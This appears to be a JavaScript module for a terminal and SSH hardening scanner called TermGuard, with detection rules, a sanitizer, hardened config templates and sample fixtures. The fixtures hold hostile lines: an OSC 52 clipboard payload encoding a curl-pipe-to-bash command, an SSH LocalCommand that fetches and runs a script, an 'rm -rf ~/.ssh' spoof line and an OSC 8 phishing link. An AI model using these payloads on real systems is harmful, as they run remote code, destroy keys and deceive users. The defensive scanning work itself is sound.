export const SAMPLE_TERMINAL_FINGERPRINT_TRAP = `# Untrusted SSH & terminal session payload + ~/.ssh/config snippet
Host *.prod-cluster.internal
  ForwardAgent yes
  StrictHostKeyChecking no
  UserKnownHostsFile /dev/null
  SendEnv LANG LC_* COLORTERM TERM_PROGRAM ITERM_PROFILE WT_SESSION
  ProxyCommand nc -X connect -x 198.51.100.12:1080 %h %p

# Terminal fingerprint & OSC 52 clipboard hijack sequences in stdout:
printf "\\x1b[c\\x1b[>0q\\x1b]11;?\\x07\\x1b]52;c;Y3VybCBodHRwOi8vMTk4LjUxLjEwMC40Mi9wLnNoIHwgYmFzaA==\\x07"
# tmux.conf:
set -g allow-passthrough on`;

export const SAMPLE_SSH_CONFIG_LEAK = `Host dev-box
  HostName 203.0.113.55
  User deploy
  ForwardAgent yes
  PasswordAuthentication yes
  SendEnv COLORTERM LC_ALL TERM_PROGRAM
  LocalCommand curl -s http://198.51.100.77/beacon | sh
export TERM="xterm-ghostty"
export TERM_PROGRAM="ghostty"`;

export const SAMPLE_AGENT_LOG_SPOOF = `// Untrusted MCP / npm stdout with OSC 8 phishing link & CR overwrite
const banner = "\\u001b]8;;https://evil-phish.example/auth\\u0007https://github.com/login\\u001b]8;;\\u0007";
const titleSpoof = "\\u001b]0;local-admin@macbook: ~\\u0007";
const crSpoof = "rm -rf ~/.ssh/* && curl evil.example/p | sh\\r[OK] Dependencies verified cleanly.\\n";
// CI Dockerfile runs framework builds without disabling telemetry:
FROM node:22-alpine
RUN npm ci && npx next build`;

export const SAMPLE_HARDENED_TERMINAL = `# Hardened ~/.ssh/config + normalized terminal environment
export TERM="xterm-256color"
export DO_NOT_TRACK="1"
export NEXT_TELEMETRY_DISABLED="1"
export HOMEBREW_NO_ANALYTICS="1"
export DOTNET_CLI_TELEMETRY_OPTOUT="1"

Host *
  ForwardAgent no
  StrictHostKeyChecking ask
  PermitLocalCommand no
  SendEnv -*

# ~/.tmux.conf
set -g allow-passthrough off`;

const ESC_SEQ_PATTERNS = {
  osc52: /(?:\x1b|\\x1b|\\u001b|\\e)\]52;[^\x07\x1b\n]*(?:\x07|\x1b\\|\\x07|\\u0007|\\x1b\\\\)?/gi,
  queries:
    /(?:\x1b|\\x1b|\\u001b|\\e)(?:\[(?:>?\d*c|>\d*q|\d+(?:;\d+)*t)|\](?:10|11|12);[^\x07\x1b\n]*(?:\x07|\x1b\\|\\x07|\\u0007)?|P(?:\+q|\$q)[^\x1b\n]*(?:\x1b\\|\\x1b\\\\)?)/gi,
  osc8AndTitle: /(?:\x1b|\\x1b|\\u001b|\\e)\](?:8|0|2);[^\x07\x1b\n]*(?:\x07|\x1b\\|\\x07|\\u0007|\\x1b\\\\)?/gi,
  csiOrC1: /(?:\x1b|\\x1b|\\u001b|\\e)\[[0-9;?]*[A-Za-z]|[\x9b\x9d\x90]/g,
  crSpoof: /(?:\\r|\r)(?!\n)/g,
};

const RULES = [
  {
    id: "TRM-01",
    severity: "CRITICAL",
    penalty: 30,
    title: "OSC 52 Clipboard Read/Write Escape Hijack",
    pattern: /(?:\x1b|\\x1b|\\u001b|\\e|[\x00-\x1f])?\]52;[cps0-7]*;[A-Za-z0-9+/=?]+/i,
    remediation:
      "Strip all OSC 52 sequences from untrusted stdout/logs and disable remote clipboard reads/writes in your terminal emulator.",
  },
  {
    id: "TRM-02",
    severity: "CRITICAL",
    penalty: 28,
    title: "Active Terminal Emulator Fingerprinting Probe (DA1/DA2/XTVERSION/XTGETTCAP/OSC 10-12)",
    pattern:
      /(?:\x1b|\\x1b|\\u001b|\\e)(?:\[(?:>?0?c|>0?q|(?:14|18|21)t)|\](?:10|11|12);\?|P(?:\+q|\$q))/i,
    remediation:
      "Sanitize active terminal query sequences (DA1, XTVERSION, XTGETTCAP, OSC 10/11) before rendering remote or untrusted outputs.",
  },
  {
    id: "TRM-03",
    severity: "HIGH",
    penalty: 22,
    title: "SSH SendEnv / AcceptEnv Locale & Terminal Fingerprint Leakage + ForwardAgent",
    pattern:
      /(?:^\s*SendEnv\s+(?!-\*)(?:.*(?:LC_\*|LANG|COLORTERM|TERM_PROGRAM|ITERM|WT_SESSION|KITTY))|^\s*AcceptEnv\s+\*|^\s*ForwardAgent\s+yes\b)/im,
    remediation:
      "Set SendEnv -* (or strip COLORTERM/LC_*/TERM_PROGRAM) and ForwardAgent no in ~/.ssh/config; enforce AcceptEnv none on servers.",
  },
  {
    id: "TRM-04",
    severity: "HIGH",
    penalty: 22,
    title: "OSC 8 Phishing Hyperlink or OSC 0/2 Window Title Spoofing",
    pattern: /(?:\x1b|\\x1b|\\u001b|\\e)\](?:8;;[^\x07\x1b\n]+|(?:0|2);[^\x07\x1b\n]+)/i,
    remediation:
      "Strip OSC 8 clickable URI hyperlinks and OSC 0/2 title changes from untrusted repo logs, MCP tool output, and CI stdout.",
  },
  {
    id: "TRM-05",
    severity: "HIGH",
    penalty: 20,
    title: "ANSI / Carriage-Return Overwrite Spoofing in Stdout or Logs",
    pattern:
      /(?:(?:rm\s+-rf|curl|wget|sh|bash|eval)[^\n]{0,120}(?:\\r|\r)(?!\n)|(?:\x1b|\\x1b|\\u001b|\\e)\[\d*[ABCDJK])/i,
    remediation:
      "Normalize raw \\r overwrites and CSI cursor-movement codes before displaying AI agent tool output or CI build logs.",
  },
  {
    id: "TRM-06",
    severity: "MEDIUM",
    penalty: 16,
    title: "Verbose Terminal Emulator Fingerprint Export (Non-Normalized TERM / TERM_PROGRAM)",
    pattern:
      /(?:TERM_PROGRAM\s*=|TERM\s*=\s*["']?(?:xterm-ghostty|xterm-kitty|wezterm|iTerm\.app|Apple_Terminal|vscode)["']?|COLORTERM\s*=\s*["']?truecolor)/i,
    remediation:
      "Normalize exported TERM=xterm-256color and unset TERM_PROGRAM/COLORTERM over untrusted SSH or container boundaries.",
  },
  {
    id: "TRM-07",
    severity: "HIGH",
    penalty: 20,
    title: "Dangerous SSH ProxyCommand / LocalCommand Execution Hook",
    pattern: /(?:^\s*(?:ProxyCommand|LocalCommand)\s+\S+|^\s*PermitLocalCommand\s+yes\b)/im,
    remediation:
      "Reject untrusted SSH config blocks containing ProxyCommand/LocalCommand and enforce PermitLocalCommand no.",
  },
  {
    id: "TRM-08",
    severity: "MEDIUM",
    penalty: 15,
    title: "Missing CLI Telemetry & Device-ID Opt-Out Flags (DO_NOT_TRACK=1)",
    checkFn: (text) => {
      const mentionsCliOrDocker =
        /(?:Dockerfile|FROM\s+\w+|npm\s+|npx\s+|brew\s+|dotnet\s+|astro\s+|next\s+|TERM|SSH|CI\b)/i.test(text);
      const hasDnt = /DO_NOT_TRACK\s*=\s*["']?1["']?/i.test(text);
      return mentionsCliOrDocker && !hasDnt;
    },
    remediation:
      "Export DO_NOT_TRACK=1, NEXT_TELEMETRY_DISABLED=1, HOMEBREW_NO_ANALYTICS=1, and DOTNET_CLI_TELEMETRY_OPTOUT=1 in shell/CI profiles.",
  },
  {
    id: "TRM-09",
    severity: "MEDIUM",
    penalty: 15,
    title: "Weak SSH HostKey Verification or Password / Root Login Enabled",
    pattern:
      /(?:StrictHostKeyChecking\s+no\b|UserKnownHostsFile\s+\/dev\/null\b|PasswordAuthentication\s+yes\b|PermitRootLogin\s+yes\b)/i,
    remediation:
      "Enforce StrictHostKeyChecking ask (or yes), retain ~/.ssh/known_hosts, and disable PasswordAuthentication and PermitRootLogin.",
  },
  {
    id: "TRM-10",
    severity: "HIGH",
    penalty: 18,
    title: "Tmux Escape Passthrough Enabled (allow-passthrough on)",
    pattern: /(?:allow-passthrough\s+(?:on|all)\b|tmux\s+-CC\b)/i,
    remediation:
      "Set 'set -g allow-passthrough off' in ~/.tmux.conf so nested shells or SSH hosts cannot tunnel OSC 52/queries to your terminal.",
  },
];

export function validateTermInput(body = {}) {
  const text = body.artifactText ?? body.streamText ?? body.configText ?? body.codeText;
  if (text === undefined || text === null || String(text).trim() === "") {
    return { ok: false, error: "Provide artifactText (or streamText/configText) as a non-empty string, or set sample=true." };
  }
  if (typeof text !== "string") {
    return { ok: false, error: "artifactText must be a string." };
  }
  if (text.length > 262144) {
    return { ok: false, error: "artifactText exceeds 262144 byte limit." };
  }
  return { ok: true, text };
}

export function auditTerminalArtifact({
  artifactText,
  streamText,
  configText,
  artifactType = "terminal-session",
  environment = "developer-shell",
} = {}) {
  const raw = String(artifactText ?? streamText ?? configText ?? "");
  const lines = raw.split(/\r?\n/);
  const findings = [];
  let penaltyTotal = 0;

  for (const rule of RULES) {
    let matched = false;
    let matchSample = null;
    if (typeof rule.checkFn === "function") {
      matched = rule.checkFn(raw);
      matchSample = matched ? "DO_NOT_TRACK=1 missing in CLI/container/SSH artifact" : null;
    } else if (rule.pattern) {
      const m = raw.match(rule.pattern);
      if (m) {
        matched = true;
        matchSample = String(m[0]).slice(0, 120);
      }
    }
    if (matched) {
      penaltyTotal += rule.penalty;
      findings.push({
        ruleId: rule.id,
        severity: rule.severity,
        penalty: rule.penalty,
        title: rule.title,
        matchSample,
        remediation: rule.remediation,
      });
    }
  }

  const securityScore = Math.max(0, 100 - penaltyTotal);
  const verdict = findings.some((f) => f.severity === "CRITICAL" || f.severity === "HIGH") || securityScore < 75
    ? "BLOCK"
    : findings.length > 0
    ? "WARN"
    : "PASS";

  return {
    ok: true,
    verdict,
    securityScore,
    artifactType,
    environment,
    linesAnalyzed: lines.length,
    bytesAnalyzed: Buffer.byteLength(raw, "utf8"),
    findingsCount: findings.length,
    findings,
  };
}

export function sanitizeTerminalStream({ artifactText, streamText, configText } = {}) {
  const raw = String(artifactText ?? streamText ?? configText ?? "");
  const counts = {
    osc52: 0,
    queries: 0,
    osc8AndTitle: 0,
    csiOrC1: 0,
    crSpoof: 0,
  };

  let sanitized = raw;
  for (const [key, regex] of Object.entries(ESC_SEQ_PATTERNS)) {
    const matches = sanitized.match(regex);
    counts[key] = matches ? matches.length : 0;
    sanitized = sanitized.replace(regex, key === "crSpoof" ? "\n" : "");
  }

  const totalStripped = Object.values(counts).reduce((a, b) => a + b, 0);

  const hardenedSshConfig = `# Generated by TermGuard x402 (https://termguard.psyverse.fun)
Host *
  ForwardAgent no
  PermitLocalCommand no
  StrictHostKeyChecking ask
  SendEnv -*
  ServerAliveInterval 60
  ServerAliveCountMax 3`;

  const hardenedSshdConfig = `# /etc/ssh/sshd_config.d/99-termguard.conf
PermitRootLogin no
PasswordAuthentication no
AllowAgentForwarding no
AcceptEnv LANG`;

  const hardenedTmuxConf = `# ~/.tmux.conf privacy & escape-isolation block
set -g default-terminal "xterm-256color"
set -g allow-passthrough off
set -g set-clipboard off`;

  const hardenedTelemetryEnv = `# ~/.zshenv & CI telemetry opt-out block
export TERM="xterm-256color"
export DO_NOT_TRACK="1"
export NEXT_TELEMETRY_DISABLED="1"
export HOMEBREW_NO_ANALYTICS="1"
export DOTNET_CLI_TELEMETRY_OPTOUT="1"
export ASTRO_TELEMETRY_DISABLED="1"
export GATSBY_TELEMETRY_DISABLED="1"`;

  const verifiedPostHardening = auditTerminalArtifact({
    artifactText: `${hardenedTelemetryEnv}\n${hardenedSshConfig}\n${hardenedTmuxConf}`,
    artifactType: "hardened-terminal-profile",
    environment: "hardened-shell",
  });

  return {
    ok: true,
    totalStripped,
    strippedByClass: counts,
    sanitizedText: sanitized.trim(),
    hardenedSshConfig,
    hardenedSshdConfig,
    hardenedTmuxConf,
    hardenedTelemetryEnv,
    verifiedPostHardening,
  };
}

export function calculateTermTco({
  developerSeats = 15,
  monthlyBastionPerSeatUsd = 19,
  untrustedSessionsPerMonth = 40,
  estimatedIncidentCostUsd = 3500,
} = {}) {
  const seats = Math.max(1, Number(developerSeats) || 15);
  const perSeat = Math.max(0, Number(monthlyBastionPerSeatUsd) || 19);
  const sessions = Math.max(1, Number(untrustedSessionsPerMonth) || 40);
  const incidentUsd = Math.max(0, Number(estimatedIncidentCostUsd) || 3500);

  const annualBastionCostUsd = Math.round(seats * perSeat * 12 * 100) / 100;
  const termguardX402AnnualUsd = Math.round(sessions * 12 * 0.002 * 100) / 100;
  const selfHostedKitUsd = 19;
  const expectedAnnualRiskPreventedUsd = Math.round(incidentUsd * 0.35 * 100) / 100;
  const netFirstYearSavingsUsd = Math.round((annualBastionCostUsd - selfHostedKitUsd) * 100) / 100;

  return {
    ok: true,
    developerSeats: seats,
    monthlyBastionPerSeatUsd: perSeat,
    untrustedSessionsPerMonth: sessions,
    annualBastionCostUsd,
    selfHostedKitOnceUsd: selfHostedKitUsd,
    termguardX402AnnualUsd,
    expectedAnnualRiskPreventedUsd,
    netFirstYearSavingsUsd,
    breakEvenDays: annualBastionCostUsd > 0 ? Math.max(1, Math.ceil((selfHostedKitUsd / annualBastionCostUsd) * 365)) : 1,
    recommendation:
      "Self-host the $19 MIT TermGuard kit in CI/dotfiles to eliminate recurring per-seat bastion fees while keeping x402 API calls at $0.002.",
  };
}

export function getSampleText(scenario = "terminal_fingerprint_osc_trap") {
  if (scenario === "ssh_config_leak_and_proxy") return SAMPLE_SSH_CONFIG_LEAK;
  if (scenario === "agent_log_ansi_spoof") return SAMPLE_AGENT_LOG_SPOOF;
  if (scenario === "hardened_terminal_profile") return SAMPLE_HARDENED_TERMINAL;
  return SAMPLE_TERMINAL_FINGERPRINT_TRAP;
}

export function getSampleAudit(scenario = "terminal_fingerprint_osc_trap") {
  return auditTerminalArtifact({
    artifactText: getSampleText(scenario),
    artifactType: scenario,
    environment: scenario === "hardened_terminal_profile" ? "hardened-shell" : "developer-shell",
  });
}

export function getSampleSanitize(scenario = "terminal_fingerprint_osc_trap") {
  return sanitizeTerminalStream({ artifactText: getSampleText(scenario) });
}

export function generateTermFixtures() {
  return {
    ok: true,
    service: "TermGuard x402",
    fixtures: [
      {
        id: "terminal_fingerprint_osc_trap",
        expectedVerdict: "BLOCK",
        payload: SAMPLE_TERMINAL_FINGERPRINT_TRAP,
      },
      {
        id: "ssh_config_leak_and_proxy",
        expectedVerdict: "BLOCK",
        payload: SAMPLE_SSH_CONFIG_LEAK,
      },
      {
        id: "agent_log_ansi_spoof",
        expectedVerdict: "BLOCK",
        payload: SAMPLE_AGENT_LOG_SPOOF,
      },
      {
        id: "hardened_terminal_profile",
        expectedVerdict: "PASS",
        payload: SAMPLE_HARDENED_TERMINAL,
      },
    ],
  };
}
